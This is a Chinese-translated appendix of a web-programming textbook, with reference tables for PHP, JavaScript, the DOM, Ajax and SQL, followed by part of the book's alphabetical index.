| min, max(a, b, ...) | 一组值中的最小值或最大值 |
| pow(base, exp) | 幂运算 |
| rand() rand(min, max) | 给定范围内的随机整数，包含两端 |
| round(n) round(n, digits) | 将数字四舍五入到最接近的整数或小数位 |
| sqrt(n) | 平方根 |

### 字符串

| 函数 | 描述 |
| --- | --- |
| strlen(s) | 返回字符串的长度 |
| strtoupper(s), strtolower(s) | 将字符串大写或小写 |
| trim(s), ltrim(s), rtrim(s) | 删除字符串边缘的空白 |
| strstr(haystack, needle), strrchr(h, n) | 搜索字符串（haystack）以查看其是否从开头（strstr）或结尾（strrchr）包含另一个字符串（needle） |
| substr(s, start), substr(s, start, length) | 由起始索引和长度指定的字符串子部分 |
| str_replace(s, from, to) | 将一个子字符串的所有出现替换为另一个 |
| explode(delim, s), implode(delim, a), str_split(s) | 将字符串拆分为数组并将其重新组合 |
| strcmp(s1, s2), strcasecmp(s1, s2) | 比较两个字符串 |
| str_shuffle(s) | 随机重新排列字符串中的字母 |
| strrev(s) | 反转字符串 |
| htmlspecialchars(s) | 将字符转换为 HTML 实体引用以确保安全 |
| ord(c), chr(n) | 在 ASCII 值和字符之间转换 |
| str_pad(s, length) | 将字符串填充到特定长度 |
| str_repeat(s, times) | 从另一个字符串的重复生成字符串 |
| printf(format, ...) | 使用 C 风格 printf 语法打印格式化字符串 |
| sprintf(format, ...), sscanf(f, format, ...) | 返回格式化字符串或从字符串读取数据 |
| similar_text(s1, s2) | 返回两个字符串之间的共同字符数 |
| levenshtein(s1, s2) | 返回两个字符串之间的编辑距离（要从一个字符串转换为另一个字符串，必须添加/删除/更改多少个字符） |





| Function | Description |
| :--- | :--- |
| array_diff(a1, a2, ...) | 仅在 a1 中找到的元素组成的数组 |
| array_fill(start, length, val) | 创建包含特定值多个副本的数组 |
| array_filter(a, f) | 基于给定函数筛选元素 |
| array_flip(a) | 键与值互换后的新数组 |
| array_intersect(a1, a2, ...) | 包含在所有其他数组中找到的元素的数组 |
| array_key_exists(key, a) | 如果给定键索引在数组中找到，则返回 TRUE |
| array_keys(a), array_values(a) | 返回 a 的所有键（索引）或值组成的数组 |
| array_map(f, a) | 将给定函数应用于所有元素 |
| array_merge(a1, a2, ...) | 包含在其他数组中找到的元素并集的数组 |
| array_product(a) | 将所有元素相乘并返回乘积 |
| array_push(a, val), array_pop(a) | 从数组尾部添加/删除元素（用于将数组作为堆栈使用） |
| array_unshift(a, val), array_shift(a) | 从数组前部添加/删除元素（用于将数组作为列表或队列使用） |
| array_rand(a), array_rand(a, count) | 返回一个或多个随机选择的索引 |
| array_reduce(a, f, init) | 使用连接函数合并数组的值 |
| array_reverse(a) | 反转数组中元素的顺序并返回结果 |
| array_search(val, a) | 返回 val 首次找到的索引，或返回 FALSE |
| array_slice(a, start, len) | 仅返回给定索引的子数组 |
| array_splice(a, i, len, a2) | 用 a2 替换 a 中从 i 开始的 len 个元素 |
| array_sum(a) | 将所有元素相加并返回总和 |
| array_unique(a) | 返回没有重复值的新数组 |
| count(a) | 返回数组中的元素数量 |
| in_array(val, a) | 如果找到给定值，则返回 TRUE |
| list($var1, $var2, ...) | 将数组内容解包到变量中 |
| range(start, end), range(start, end, step) | 创建从 start 到 end 按 step 递增的数字数组 |
| rsort(a) | 将数组原地降序排序 |
| shuffle(a) | 将元素原地重新排列为随机顺序 |
| sort(a) | 将数组原地升序排序 |
| usort(a, f) | 基于给定函数对数组元素进行排序 |

## 文件输入/输出

| Function | Description |
| :--- | :--- |
| chmod(f, mode), chgrp(f, group), chown(f, owner) | 更改文件的权限、组或所有者 |
| copy(src, dst) | 将文件复制到另一个位置 |
| disk_free_space(dir) | 给定文件系统上可用的字节数 |
| file(f) | 将给定文件的行作为字符串数组返回 |
| file(f, flags) | （使用 FILE_IGNORE_NEW_LINES 删除 \n） |
| file_exists(f) | 如果找到给定文件，则返回 TRUE |
| file_get_contents(f) | 将给定文件的文本作为字符串返回 |
| file_put_contents(f, text) | 将文本写入文件，替换先前的内容 |
| file_put_contents(f, text, flags) | （使用 FILE_APPEND 标志以追加方式写入） |
| glob(pattern) | 返回与模式匹配的文件名数组 |
| filemtime(f) | 文件最后修改时间的整数时间戳 |
| fileperms(f) | 文件权限的八进制整数 |
| filesize(f) | 以整数形式返回给定文件的大小 |
| is_dir(f) | 如果找到文件且是目录，则返回 TRUE |
| is_readable(f), is_writable(f) | 如果文件可读/可写，则返回 TRUE |
| is_uploaded_file(f) | 如果给定文件名存在且表示从 HTML 表单上传的临时文件，则返回 TRUE |
| mkdir(dir) | 创建新目录 |
| mkdir(dir, perms, recursive) | |
| move_uploaded_file(f, dst) | 将上传的文件从其临时位置移动到您指定的位置 |
| rmdir(dir) | 删除目录（必须为空） |
| rename(src, dst) | 将文件重命名为新名称 |
| scandir(dir) | 返回目录中所有文件名的数组 |
| unlink(f) | 删除文件 |

## 运算符优先级

| Category | Operator(s) |
| :--- | :--- |
| Call/create instance | () new |
| Array / member | [] |
| Negation and increment | ! ~ - @ ++ -- instanceof |
| Multiply/divide | * / % |
| Addition/subtraction/concatenation | + - . |
| Relational | < <= > >= |
| Equality | == != === !== |
| Bitwise operations | & ^ |
| Logical AND | && |
| Logical OR | || |
| Ternary | ?: |
| Assignment | = += -= *= /= %= |
| English boolean operators | and or xor , |

## PDO（数据库库）

```php
$db = new PDO("mysql:dbname=database;host=server", "user name", "password");
$rows = $db->query('SQL query');
foreach ($rows as $row) { ... }
```

## 类和对象

```php
<?php
class name {
private $name; # field (data in each object)
public function __construct(name) { # constructor (initializes new objects)
statements;
}
public function name(parameters) { # method (behavior of each object)
statements;
}
}
?>
```

## JavaScript

### 类型

| Type | Description | Examples |
|---|---|---|
| Number | 整数或实数 | 42, -17, 3.14, 2.4e-6 |
| Boolean | 逻辑值 | true, false |
| String | 文本字符串 | "Hello there", 'how are you' |
| Array | 索引元素列表 | [12, 17, -5, 42] |
| Object | 包含数据和行为的实体 | {name: "Marty", age: 12} |
| function | 要执行的语句组 | function message() { alert("Hello, world!"); } |
| null | 空值 | null |
| undefined | 值的缺失；未定义的值 | undefined |

### 运算符优先级

| Category | Operator(s) |
|---|---|
| Member | . [] |
| Call/create instance | () new |
| Negation and increment | ! - ++ -- |
| Multiply/divide | * / % |
| Addition/subtraction | + - |
| Relational | < <= > >= |
| Equality | == != === !== |
| Logical AND | && |
| Logical OR | || |
| Assignment | = += -= *= /= %= |

### 字符串方法

| Method Name | Description |
| :--- | :--- |
| charAt(index) | 返回指定索引处的字符 |
| charCodeAt(index) | 返回字符的 ASCII 数值 |
| String.fromCharCode(value) | 将 ASCII 数值转换为字符串 |
| indexOf(searchStr) indexOf(searchStr, fromIndex) | 搜索字符串在字符串中首次出现的索引，如果未找到则返回 -1 |
| split(delimiter) split(delimiter, howMany) | 使用分隔符将字符串拆分为字符串数组。除非指定 howMany，否则返回所有匹配项 |
| substring(start) substring(start, stop) | 两个指定索引之间的字符 |
| toLowerCase() | 返回转换为小写的调用字符串 |
| toUpperCase() | 返回转换为大写的调用字符串 |
| trim() | 返回去除前导/尾随空白的字符串 |

### 数组方法

| Method | Description |
| :--- | :--- |
| concat(array1, ..., arrayN) | 连接两个或多个数组并返回新数组 |
| indexOf(value) | 值首次出现的索引（未找到则返回 -1） |
| join(), join(separator) | 返回由可选分隔符分隔的连接数组元素的字符串（默认逗号） |
| lastIndexOf(value) | 值最后出现的索引（未找到则返回 -1） |
| pop() | 从数组中删除最后一个元素并返回它 |
| push(value1, ..., valueN) | 向数组末尾添加一个或多个元素 |
| reverse() | 原地反转数组元素的顺序 |
| shift() | 删除并返回数组的第一个元素 |
| slice(startIndex) slice(startIndex, endIndex) | 从 startIndex 到 endIndex（不包含）的子数组 |
| splice(index, count, value1, ..., valueN) | 从给定索引开始删除数组中的 count 个元素，并在此处插入给定的新元素 |
| sort() | 原地对数组元素进行排序 |
| toString() | 将数组转换为类似 "1,2,3" 的字符串 |
| unshift(value1, ..., valueN) | 向数组前部添加一个或多个元素 |
| every, filter, forEach, map, reduce, some | 高级迭代，函数式编程 |

### Math 对象

| Property/Function | Description |
| :--- | :--- |
| Math.E | 欧拉数，自然对数的底 |
| Math.LN2 | 2 的自然对数，约为 0.693 |
| Math.PI | 圆周长与直径之比，约为 3.14159 |
| Math.abs(x) | 返回数字 x 的绝对值 |
| Math.ceil(x) | 返回大于等于数字 x 的最小整数 |
| Math.cos(x) | 返回弧度 x 的角度的余弦值 |
| Math.floor(x) | 返回小于等于数字 x 的最大整数 |
| Math.log(x) | 返回以 e 为底的 x 的对数 |
| Math.max(x, y) | 返回 x 和 y 中较大的值 |
| Math.min(x, y) | 返回 x 和 y 中较小的值 |
| Math.pow(base, exponent) | 返回 base 的 exponent 次幂 |
| Math.random() | 返回介于 0（包含）和 1（不包含）之间的伪随机数 |
| Math.round(x) | 返回数字 x 四舍五入到最接近整数的值 |
| Math.sin(x) | 返回弧度 x 的角度的正弦值 |
| Math.sqrt(x) | 返回数字 x 的平方根 |
| Math.tan(x) | 返回弧度 x 的角度的正切值 |

### 全局 DOM 对象

| Object Name | Represents |
| :--- | :--- |
| document | 当前网页 |
| history | 用户之前访问过的页面列表 |
| location | 当前网页的 URL |
| navigator | 您正在使用的网络浏览器 |
| screen | 浏览器和页面占据的屏幕区域 |
| window | 浏览器窗口 |





## DOM Objects

| Property | Type | Description |
|---|---|---|
| appendChild(node) | function | 将给定节点放置在此节点子列表的末尾 |
| checked | boolean | 复选框或单选按钮是否被选中 |
| childNodes | array | 此节点所有子节点的数组 |
| className | string | 元素的class属性（如果未设置class则为""） |
| disabled | boolean | 表单控件是否被禁用 |
| firstChild, lastChild | DOM node | 此节点子列表的开始/结束 |
| href | string | 链接(a)的目标URL |
| id | string | 元素的id属性（如果未设置id则为undefined） |
| innerHTML | string | 元素内部的HTML标记和内容，即位于其开始标签和结束标签之间（如果没有内容则为""） |
| insertBefore(new, old) | function | 将给定的新节点放置在此节点子列表中old节点之前 |
| parentNode | DOM node | 包含此节点的元素 |
| previousSibling, nextSibling | DOM node | 具有相同父节点的相邻节点 |
| removeChild(node) | function | 从此节点子列表中移除给定节点 |
| replaceChild(new, old) | function | 用新节点替换给定子节点 |
| src | string | 图像(img)的源URL |
| style | object | 表示元素样式属性的对象 |
| tagName | string | 元素的HTML标签，大写（如"DIV"） |
| textContent | string | 节点内部的文本（不含HTML标签） |
| value | string | 表单控件（如input或textarea）内部的文本 |

## window Object

| Property | Description |
| :--- | :--- |
| alert("message") | 在弹出对话框中向用户显示"message" |
| blur(), focus() | 将窗口置于前台或后台 |
| confirm("message") | 使用是/否或确定/取消框确认用户的决定 |
| open(URL, name, options) close() | 弹出新的浏览器窗口 |
| moveBy(dx, dy) moveTo(x, y) | 将浏览器窗口移动到屏幕上的(x, y)位置 |
| print() | 将网页发送到打印机 |
| prompt("message") | 在弹出框中提示用户输入一个值 |
| resizeBy(dw, dh) resizeTo(width, height) | 调整浏览器窗口大小 |
| scrollBy(dx, dy) scrollTo(x, y) | 将页面滚动到特定位置 |
| setInterval(f, delayMS), setTimeout(f, delayMS), clearInterval(timerID), clearTimeout(timerID) | 定时器（参见Events章节） |

## document Object

| Property/Method Name | Type | Description |
| :--- | :--- | :--- |
| body | DOM element | 页面body的DOM对象 |
| cookie | string | 提供给此页面的所有"cookie"（客户端数据）的字符串表示 |
| getElementsById(id) | function | 返回具有给定id属性的DOM元素 |
| getElementsByTagName(tag) | function | 返回具有给定HTML元素的DOM元素数组，如"div" |
| getElementsByName(name) | function | 返回具有给定name属性的DOM元素数组 |
| querySelector(sel), querySelectorAll(sel) | function | 返回与给定CSS样式选择器字符串匹配的第一个元素（或所有元素） |
| referrer | string | 用户在查看此文档之前查看的文档的URL |
| title | string | 标题栏中显示的网页标题 |
| URL | string | 此网页的完整URL |

## Events

| Event Name | Occurs When... |
| :--- | :--- |
| abort | 用户取消页面加载 |
| blur | 此元素失去键盘焦点 |
| change | 控件（如下拉框）的值发生变化 |
| click | 单击对象（鼠标按下后释放） |
| contextmenu | 用户右键单击以弹出上下文菜单 |
| dblclick | 双击对象（连续两次快速单击） |
| focus | 此元素获得键盘焦点 |
| keydown | 用户在该元素拥有键盘焦点时按下按键 |
| keypress | 用户在该元素拥有键盘焦点时按下并释放按键（跨浏览器标准化程度不高） |
| keyup | 用户在该元素拥有键盘焦点时释放按键 |
| load | 页面加载完成 |
| mousedown | 按下鼠标按钮 |
| mousemove | 鼠标光标在此元素内移动 |
| mouseout | 鼠标光标移出此元素 |
| mouseover | 鼠标光标移入此元素 |
| mouseup | 释放鼠标按钮 |
| reset | 表单正在重置 |
| select | 用户在元素中选择文本 |
| submit | 表单正在提交 |
| unload | 用户选择离开页面 |

## JSON Functions

| Function Name | Description |
| :--- | :--- |
| JSON.parse(text) | 将给定的JSON数据字符串转换为等效的JavaScript对象并返回该对象 |
| JSON.stringify(object) | 将JavaScript对象转换为JSON数据字符串；JSON.parse的补充 |

## Ajax XMLHttpRequest Object

| Property/Method Name | Behavior |
|---|---|
| abort() | 停止正在进行的Web请求 |
| onreadystatechange | 当Web请求状态改变时触发的事件 |
| open(method, url, async) | 开始一个Web请求 |
| readyState | Web请求的当前状态 |
| responseJSON | 表示已获取数据的JSON对象 |
| responseText | 表示已获取数据的字符串 |
| responseXML | 已获取的XML数据，作为DOM文档 |
| send(data) | 在open之后调用以完成Web请求 |
| status | Web服务器返回的HTTP状态码 |
| statusText | Web服务器关于其状态返回的文本 |

## SQL

### 查询数据

```
SELECT [DISTINCT] column1, column2, ..., columnN
FROM table
WHERE predicate(s)
```

### 插入 / 更新 / 删除值

```
INSERT INTO table [(column1, column2, ..., columnN)]
VALUES (value1, value2, ..., valueN)
```

```
UPDATE table SET column1 = value1, column2 = value2, ..., columnN = valueN
WHERE predicate(s)
```

```
DELETE FROM table WHERE condition(s)
```

### 多表查询（连接）

```
SELECT column(s) FROM table1
JOIN table2 ON condition(s)
JOIN tableN ON condition(s)
WHERE condition(s);
```

### 关于数据库和表的元数据

```
SHOW DATABASES;
USE database;
SHOW TABLES;
DESCRIBE table;
```

## Index

- $ 函数 ........................ 384, 394
- $$ 函数
  - 滥用 ...................... 367
- .com .............................. 8
- AAC ............................... 43
- 绝对位置 ................. 126
- 绝对URL ...................... 23
- 无障碍 ..................... 268
  - 检查清单 ..................... 270
- 冒险推荐器
  - 最终版本 ................. 534
  - 安全性 ................... 607
- Ajax .............................. 442
  - 异步 .................. 448
  - 错误 ........................ 447, 454
  - 历史 ....................... 444
  - responseText属性 ......... 445
  - responseXML属性 .......... 461
  - 安全 ...................... 582
  - 安全与调试 ........ 456
  - 同步请求 .......... 445
  - 与Prototype一起 ................ 451
- Ajax.InPlaceEditor ................ 407
- Ajax.Request ...................... 452
  - 选项 ....................... 452
- alert函数 .................... 279
  - 用于调试 ................. 293
- 对齐 ......................... 64, 123
  - 设计 ........................ 259
- 神奇加法器 ..................... 297
- 神奇乘法器 ................ 288
- 锚 ............................ 8, 25
- 动物游戏
  - 最终版本 ................. 486
- 匿名函数 ................ 343
- Apache ............................ 7
- ARPANET ........................... 2
- 数组
  - 关联数组 ................... 233, 384, 526
- JavaScript ........................ 284, 314
- PHP ............................... 155, 164, 181
- ASP.NET ........................... 11
  - 异步通信 .... 443
  - 属性 ..................... 22
  - 属性选择器 ............ 223
  - 音频 ......................... 41
  - 自动补全
    - 属性 ................. 211
    - Autocompleter.Local ....... 406
    - Scriptaculous ............. 406
- Autocompleter.Local ............... 406
- 蒂姆·伯纳斯-李 .................. 2
- 闪烁标签 ......................... 65
- 边框 ............................ 100
  - 折叠 ..................... 102
  - 属性 .................... 101
  - 圆角 ........................ 102
- 盒模型 ......................... 100
- 面包屑 ........................ 264, 265
- 埃里克·巴特勒 ...................... 616
- 按钮 ............................ 278
- 阿曼达·坎普 ...................... 466
- 笛卡尔积（数据库查询） ... 509
- 层叠样式表 ............ 见CSS
- 居中块级元素 .......... 122
- CERN .............................. 2
- 字符实体引用 ........ 37
- 字符集 ..................... 46
- 复选框 .......................... 213
  - 与单选按钮/菜单相比 ......... 219
- Chrome（浏览器）
  - Cookie ....................... 544
- Chrome（Web浏览器） .............. 7
- 类选择器 .................... 73
- clear属性 .................... 112
- 客户端代码 ....................... 190
- 客户端脚本 ............. 276
- 代码注入 .................... 585
- 颜色
  - 正确用法 .................. 256





- 彩色方块.....415
- 最终版本.....376
- 颜色.....55
  - 十六进制.....56
  - 命名.....55
  - RGB.....56
- 列
  - 设计.....259
- 注释
- CSS.....57
- HTML.....21
- JavaScript.....287
- PHP.....162
- 编译器.....44
- 确认函数.....320
- 构造函数
  - 在 PHP 中.....190
- 内容.....16
- 上下文选择器.....94
- 直接.....95
- Cookie.....541
  - Cookie.js 库.....550
  - 在 JavaScript 中.....549
  - 在 PHP 中.....546
  - 误区.....542
  - 使用 Cookie 编程.....546
  - 跟踪.....542
- Cookie.js 库.....550
- 道格拉斯·克罗克福德.....295, 参见 JSLint
- 跨站请求伪造.....579, 617
  - 防御.....619
- 跨站脚本.....579, 585
  - 防御.....588
- CSRF.....参见 跨站请求伪造

- CSS.....11, 51
  - 对齐 (垂直).....123
  - 属性选择器.....223
  - 边框.....100
  - 盒模型.....参见 盒模型
  - 颜色.....55
  - 注释.....57
  - 上下文选择器.....94
  - 浮动属性.....110
  - 字体.....59, 62

  - 外边距.....105
  - 与 HTML 混合.....54
  - 溢出.....115
  - 内边距.....104
  - 定位.....125
  - 属性.....52
  - 伪类.....75
  - 规则.....51
  - 选择器.....51
  - 大小和定位.....121
  - 特异性.....97
  - 文本属性.....64
  - 验证器.....77
- CSS Zen Garden.....145
- CSS3.....51
  - border-radius.....102
  - 列.....118
  - 嵌入字体.....63
  - 透明度.....133
  - 伪类.....600
- Daisy.....参见 cow, 参见 Dizzles
- 数据库.....490
  - 连接.....517
  - 外键.....511
  - imdb.....492
  - 与 PHP 交互.....516
  - 键.....511
  - 动机.....491
  - 权限.....612
  - 主键.....511
  - 查询.....517
- 声明式编程语言.....493
- 定义列表.....32
- 拒绝服务.....579
- 已弃用.....51
- 设计模式.....263
- display 属性.....130
- div.....92
- DNS.....8
  - 根服务器.....8
- document 对象.....337
- 文档对象模型.....281
  - 创建节点.....367
  - document 对象.....337
  - 元素属性.....288
  - 全局对象.....336
  - history 对象.....338
  - location 对象.....338
  - navigator 对象.....338
  - 节点属性.....361
  - 节点.....359
  - Prototype 的方法.....386
  - screen 对象.....338
  - 选择元素.....362
  - 样式.....352
  - 文本.....349
  - 遍历.....361
  - 使用 Prototype 遍历.....388
  - 树.....359
  - 使用 DOM 对象.....287
  - window 对象.....336
- XML.....462
- 文档类型定义 (DTD).....459
- Dojo.....380
- DOM................... 参见 文档对象模型
- dom:loaded 事件.....425
- 域名.....8
- 域名系统.....参见 DNS
- 《不要让我思考》.....254, 255, 260, 272
- DoS................... 参见 拒绝服务
- 互联网泡沫.....8
- 拖放.....399
- Draggable.....399
- Droppable.....400
- 动态内容.....149
- ECMA.....44
- ECMAScript.....275
- 元素.....16
  - 块级元素.....17
  - 居中 (块).....122
  - 空元素.....20
  - 行内元素.....21
  - 行内样式.....122
  - 嵌套.....28
  - 可见性.....130
- 嵌入式代码.....149
- 空元素...................... 参见 元素, 空
- 转义序列.....296
- 事件.....277, 410
  - 常见错误.....342, 346, 426
  - Event 对象.....411
    - 表单.....411
    - 键盘.....418
    - 鼠标.....412
    - 页面.....424
    - 定时器.....426
  - 事件属性.....279
  - 事件处理程序.....277
  - 事件驱动编程.....277
- 表达式块.....172
  - 常见错误.....174
- Factorializer.....301
- 假值.....163, 308
- 喜爱的乐队.....317
- 收藏夹图标 ("favicon").....54
- 《搏击俱乐部》.....518
- Firebug.....107, 291, 351, 436, 456
- Firefox.....7
  - Cookie.....544
- Firesheep (浏览器插件).....616
- 固定定位.....128
- 闪现消息.....568
- Flickr.....443
- 浮动.....110
  - 使元素适应.....114
  - 多列.....117
  - 页面中过晚.....116
- 焦点.....419
- 字体.....59
  - 嵌入.....63
  - 通用字体.....60
  - 等宽字体.....60
  - 衬线字体.....59
  - 大小.....60
  - 样式和粗细.....62
- 表单.....206
  - 复选框.....213
  - 常见错误.....214
  - 控件.....210
  - 控件, 选择.....266
  - 设计.....265
  - 事件.....422
  - 字段集.....223
  - 隐藏参数.....228
  - HTML5.....211, 212, 220
  - 标签.....215
  - 菜单和列表.....217
  - 服务器端处理.....233
  - 重置按钮.....219
  - 样式化.....223
  - 提交按钮.....208
  - 文本框.....210
  - 上传文件.....231
- 框架.....263
- FTP.....3, 8
- GET 请求.....229
- getElementById 函数...282, 288, 362, 385
- glob.....189
- 全局变量...177, 233, 314, 375, 416, 427, 437, 448, 481
- Gmail.....443
- God.....476, 482
- Google.....7
  - Chrome.....7
- 绿湾包装工.....406
- H.264.....43
- Hangman.....330
  - 最终版本.....330
- HCI ... 参见 人机交互
- height 属性.....121
- 隐藏输入参数.....228
- history 对象.....338
- 主页.....260
- Homestar Runner.....12
- 水平线.....20
- HTML.....7, 11
  - 按钮.....278
  - 注释.....21
  - div.....92
  - 表单.....206
  - 标题.....18
  - 历史.....14
  - 输入控件.....208, 231
  - 链接到 CSS 文件.....53
  - 列表.....29
  - 页面结构.....16
  - 段落.....17
  - 预格式化文本.....39
  - 引用.....36
  - 语义化.....20
  - span.....93
  - 表格.....33
  - 验证器.....44
- HTML5.....15
  - audio 标签.....41
  - classList 属性.....357
  - 表单属性.....211
  - 表单控件.....212, 220
  - 表单, 设计.....267
  - 历史.....14
  - innerHTML 属性.....288
  - querySelectorAll.....366
  - 正则表达式.....598
  - 页面区块标签.....93
  - video 标签.....41
- HTML 编码.....238, 593
- HTTP.....8, 9
  - GET.....9
  - GET vs. POST.....229
  - HEAD.....9
  - HTTPS.....616
  - POST.....9
  - PUT.....9
  - referrer 头.....619
  - 状态码.....9
- 人机交互.....254
- 超链接 ... 参见 link
- 超文本传输协议 ... 参见 HTTP
- ID 选择器.....72
- IE ... 参见 Internet Explorer
- IE6 ... 参见 垃圾, 一坨 ... 3, 44
- iETF.....4
- iconfig.....4
- 图像.....22
  - 下方空间.....124
  - 间距图像.....105
- IMAP.....3
- imdb 数据库.....492
- 命令式编程语言.....493
- 隐式参数.....190
- 无限重复.....312
- 继承.....71
  - CSS.....71
- innerHTML 属性.....282, 288, 349
- 互联网.....2
- Internet Explorer.....7
  - Cookie.....544
- Internet Information Services (IIS).....7
- Internet Movie Database (IMDb).....491
- 互联网协议 (IP).....3
- 解释型语言.....150, 276
- 解释型字符串.....161
- 解释器.....44
- 惊叹问号.....38
- IP 地址.....3, 8
- ipconfig.....4




- ISO ........................ 44
- 杰克布定律 .............. 257
- Java ..................... 11
- JavaScript ............... 11, 275
- alert 函数 ........... 279, 293
- 算术运算符 ..... 285
- 数组方法 ............ 316
- 数组 ................... 314
- 布尔类型 ............. 308
- 注释 ................. 287
- 比较运算符 ..... 306
- Cookie .................. 549
- 调试 ................ 290
- 对话框 ............. 320
- do/while 循环 ............ 313
- 表达式 .............. 285
- for 循环 ................. 301
- 函数 ................ 318
- getElementById 函数 ........ 282, 288, 362, 385
- 全局变量 ......... 314
- if/else 语句 ........ 307
- innerHTML 属性 ..... 282, 288, 349
- JSLint ................... 295
- 局部变量 .......... 314
- 逻辑运算符 ........ 310
- Math 对象 .............. 302
- noscript 元素 ......... 280
- null ..................... 303, 309
- Number 类型 .............. 284
- 对象字面量 ........... 469
- 参数 ............... 318
- 优先级 ............... 311
- RegExp 对象 ............ 604
- 正则表达式 ...... 603
- 关系运算符 ..... 306
- return ................... 319
- setTimeout 函数 ...... 426
- String 方法 ........... 299
- String 类型 .............. 296
- this 关键字 ............. 345
- 类型 .................... 284
- undefined ................ 293, 303, 309
- 非侵入式 .............. 339
- 变量 ................ 286
- while 循环 ............... 312
- XML DOM .................. 462
- XMLHttpRequest 对象 ........ 442, 445, 450, 462
- 连接 (数据库查询) .... 509
- jQuery ................... 380
- JScript .................. 参见 JavaScript
- JSLint ................... 295
- JSON ..................... 469
- 数据格式 .............. 470
- 全局函数 ......... 472
- 键 ......................
- 外键 .................. 511
- 主键 .................. 511
- 键 (数据库) ........... 511
- 键盘事件 ........... 418
- 属性 ............... 419
- Prototype 的常量 .... 420
- 关键字堆砌 ............. 57
- 克鲁格，史蒂夫 .............. 254, 255, 260
- 布局 ................... 259
- 网格 .................... 262
- 多列 ............. 117
- 不与表格一起使用 .......... 35
- 视觉设计 ............ 256
- 勒多夫，拉斯穆斯 .......... 149
- 链接 ..................... 25
- 有效的链接文本 ...... 265
- 目标 ................... 25
- location 对象 .......... 338
- 弱类型 ............. 286
- malt.io .................. 8
- 外边距 ................... 105
- auto ..................... 122
- collapse ................. 105
- 属性 ............... 105
- 标记 ................... 16
- MDS (密码学) ....... 613, 620
- 记忆碎片 .................. 502, 510, 513, 参见 Jankis, Sammy
- 菜单 .....................
- 飞出菜单 .................. 264
- 水平 ............... 263
- 垂直 ................. 264
- 与复选框/单选按钮相比 .... 219
- meta ..................... 46
- meta 刷新 ............. 47
- 元数据 ................. 46
- 方法 ................... 282
- Microsoft.XMLHTTP ........ 444
- 米勒，杰西卡 .......... 80, 81, 195, 216, 226, 286, 382, 446, 458, 526
- MIME 类型 ............... 10
- 等宽 .................... 60
- MooTools ..................... 380
- 鼠标事件 .................. 412
- 非标准属性 ...... 415
- Prototype 的方法 .......... 415
- MP3 .......................... 43
- 乘法测验 .......... 438
- 最终版本 ................ 438
- MySQL ........................ 490, 512, 533
- 连接 ................... 494
- PHP 函数 ................ 526
- 名称转换器 ............... 299, 300
- navigator 对象 ............. 338
- 尼尔森，雅各布 ............... 257
- noscript 元素 ............. 280
- 通知 ....................... 158
- 面向对象编程 .. 190
- Ogg .......................... 43
- 不透明度 ...................... 133
- OpenOffice.org ............... 459
- Opera (网络浏览器) .......... 7
- 溢出 ..................... 115
- 数据包 ....................... 2
- 内边距 ...................... 104
- 属性 ................... 104
- 页面事件 ................... 424
- 纸娃娃 .................. 401, 参见 girlly
- 纸原型 .............. 258
- 参数 ................... 155, 318
- parseFloat ................... 298
- parseInt ..................... 298
- 按引用传递 ............ 176
- PDO .......................... 517
- 错误检查 ............... 522
- PDOStatement ................. 519, 612
- 输入净化 ............. 609
- PeriodicalExecuter ........... 427
- Perl ......................... 11
- 鳳凰城太阳 ................. 364, 参见 NBA 冠军
- PHP .......................... 11, 149, 203
- $ COOKIE ..................... 547
- $ FILES ...................... 239
- $ GET ........................ 233
- $ POST ....................... 233
- $ REQUEST .................... 233
- $ SERVER ..................... 619
- $_SESSION .................... 555
- 算术运算符 ......... 156
- 数组函数 .............. 182
- 数组 ....................... 181
- 赋值运算符 ......... 158
- 关联数组 ........... 233, 236
- 基本语法 ................. 151
- 类 ...................... 190
- 注释 ..................... 162
- Cookie ...................... 546
- 数据库查询 ............ 517
- 日期和时间 .............. 548
- do/while 循环 ................ 165
- echo 语句 ............... 参见 print 语句
- 嵌入式 ..................... 170
- 表达式块 ............. 172
- 文件 I/O ..................... 186
- for 循环 ..................... 164
- foreach 循环 ................. 185
- 函数 .................... 175
- HTML 编码 ................ 588
- if/else 语句 ............ 164
- include ...................... 178
- 解释字符串 .......... 161
- 逻辑运算符 ............ 163
- Math 常量 ............... 157
- Math 函数 ............... 157
- 对象 ...................... 190
- 参数 ................... 155, 176
- PDO .......................... 517
- php.ini ...................... 559
- print 语句 .............. 152
- 处理表单 ............. 233
- 正则表达式 .......... 601
- 作用域 ........................ 177
- 会话 ..................... 555
- 字符串连接 ......... 159
- 字符串函数 ............. 161
- 字符串 ...................... 158
- 超全局变量 ................. 233
- 类型转换 ................. 155
- 类型 ........................ 155
- 上传文件 ............... 239
- 变量 .................... 157
- while 循环 ................... 165
- 像素 ........................ 61
- POP3 ......................... 3
- 端口 ......................... 5, 8
- 定位 .....................
- absolute ..................... 126
- fixed ........................ 128
- relative ..................... 126
- position 属性 ............ 125
- POST 请求 ................. 229
- 重新提交 ................. 230
- 动物之力查找器 .......... 556
- PPP .......................... 3
- 预格式化 ................ 39
- 预处理语句 ........... 610
- 过程式编程语言 ........ 150
- prompt 函数 .............. 320
- 属性 ..................... 52
- 协议 ..................... 2
- 无状态 .................... 9, 540
- Prototype .................... 380, 393, 408
- $ 函数 ................... 384, 394
- Ajax 功能 ................ 451
- 数组方法 ................ 382
- DOM 对象方法 ........... 386
- domloaded 事件 .............. 425
- 事件方法 ................ 412
- 键码常量 ........... 420
- 鼠标事件方法 .......... 415
- Number 方法 ............... 381
- Object 方法 ............... 384
- PeriodicalExecuter ........... 427
- 选择节点组 .... 390
- 字符串方法 ............... 385
- 样式 ...................... 387
- 遍历 DOM ............... 388
- 伪类 ................. 75, 600
- Python ....................... 11
- 查询 ........................ 491
- 2002 年以来的女喜剧演员 ....... 513
- 设计 .................... 513
- 查询参数 .............. 207
- HTML 编码 ................ 238, 593
- 查询字符串 ................. 8, 207
- querySelectorAll ............. 366
- Quirksmode ................... 145, 333, 378, 411, 440, 575
- 单选按钮 ................. 与复选框/菜单相比 ......... 219
- RDBMS ...................... 490
- 冗余 ................. 178
- 冗余 ................. 178
- 引用变量 ......... 158
- 雷格斯，斯图尔特 .............. 47, 466
- 正则表达式 ......... 595
- 在 HTML 中 .................... 598
- 在 JavaScript 中 .............. 603
- 在 PHP 中 ..................... 601
- 语法 ..................... 595, 598
- 关系数据库 ........ 490
- 相对定位 ....... 126
- 相对 URL ............... 23
- RFC ........................ 3
- 路由器 ..................... 4
- Ruby on Rails .............. 11
- Safari ..................... Cookie ................... 544
- Safari (网络浏览器) ..... 7
- 架构 ..................... XML ....................... 459
- 作用域 ...................... 177
- screen 对象 .............. 338
- 屏幕阅读器 .............. 22
- 脚本 ..................... 279
- Scriptaculous .............. 380, 393
- 自动补全 .............. 406
